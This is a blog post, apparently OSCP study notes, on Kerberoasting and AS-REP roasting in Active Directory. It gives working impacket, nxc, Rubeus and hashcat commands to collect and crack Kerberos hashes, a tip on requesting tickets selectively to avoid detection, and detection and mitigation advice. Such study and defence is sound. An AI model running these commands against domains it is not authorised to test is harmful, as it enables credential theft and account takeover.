---
lang: en
title: "Kerberoasting and AS-REP roasting: same idea, different targets"
date: 2026-12-27 08:50:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, kerberos, kerberoasting]
description: "What each attack collects, what it requires, how to run it from Linux or Windows, and how to detect it."
---

## When to use this

- **AS-REP roasting**: you have a list of user names, with or without a password.
- **Kerberoasting**: you have any valid domain account. No privilege is needed.

Both give you data encrypted with a key derived from a password, which you then try to guess offline, with no further failed login on the domain.

| | AS-REP roasting | Kerberoasting |
|---|---|---|
| Account needed | no | yes, any |
| Target | an account without pre-authentication | a user account with an SPN |
| Cause | an unusual option on the account | normal Kerberos behaviour and a weak password |
| Collected | the encrypted part of the AS-REP | the service ticket (TGS) |
| Hashcat mode (RC4) | 18200 | 13100 |

## Quick commands

AS-REP roasting, first with a list of names only, then with an account:

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip $DC -no-pass -format hashcat -outputfile asrep.txt
nxc ldap $DC -u "$USER" -p "$PASS" --asreproast asrep.txt
```

Kerberoasting: list the accounts, then request one ticket:

```bash
impacket-GetUserSPNs corp.local/"$USER":"$PASS" -dc-ip $DC
impacket-GetUserSPNs corp.local/"$USER":"$PASS" -dc-ip $DC -request-user svc_sql -outputfile tgs.txt
nxc ldap $DC -u "$USER" -p "$PASS" --kerberoasting tgs.txt
```

From a Windows session:

```powershell
.\Rubeus.exe kerberoast /stats
.\Rubeus.exe kerberoast /user:svc_sql /outfile:tgs.txt
```

Guess the password offline:

```bash
hashcat -m 18200 asrep.txt wordlist.txt
hashcat -m 13100 tgs.txt wordlist.txt
```

## How it works

**Pre-authentication** requires a user to prove they know the password before the domain controller answers. When the option "Do not require Kerberos preauthentication" is set, anyone can ask for that user, and part of the answer is encrypted with the key of the user.

**A service ticket** is encrypted with the key of the account that runs the service. Any authenticated user may request one: this is how Kerberos works, not a bug. The weakness is a password chosen by a human. Computer accounts and gMSA have long random passwords, so their tickets are not worth trying.

**RC4 or AES.** An RC4 ticket (`$krb5tgs$23$`) is much faster to test than an AES one (`$krb5tgs$17$` or `$krb5tgs$18$`, modes 19600 and 19700). Look at the prefix before choosing the mode.

## Common mistakes

- **Requesting every ticket at once.** It is the easiest behaviour to detect. List first, look at the groups of each account, then request the useful one.
- **Reading an empty AS-REP result as a failure.** Most accounts are simply not affected.
- **Insisting on a strong password.** If a good wordlist with rules fails, move on.
- **A clock error.** See the note on [Kerberos errors](/posts/kerberos-errors-and-what-they-mean/).

## Detection and mitigation

- Replace service accounts with gMSA. If that is impossible, use random passwords of 25 characters or more.
- Remove "Do not require Kerberos preauthentication" everywhere.
- Allow only AES for service accounts, and remove them from privileged groups.
- Alert on one account requesting many service tickets in a short time (event 4769), particularly in RC4.
- For AS-REP roasting, look at event 4768 with pre-authentication type 0.
- Create a decoy account with an SPN that no service uses: any request for it is suspicious.

To audit your own domain:

```powershell
Get-ADUser -Filter 'DoesNotRequirePreAuth -eq $true'
Get-ADUser -Filter 'ServicePrincipalName -like "*"' -Properties ServicePrincipalName, PasswordLastSet, MemberOf
```

## References

- [MITRE ATT&CK T1558.003: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)
- [MITRE ATT&CK T1558.004: AS-REP Roasting](https://attack.mitre.org/techniques/T1558/004/)
- [Group Managed Service Accounts (Microsoft)](https://learn.microsoft.com/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts/group-managed-service-accounts-overview)
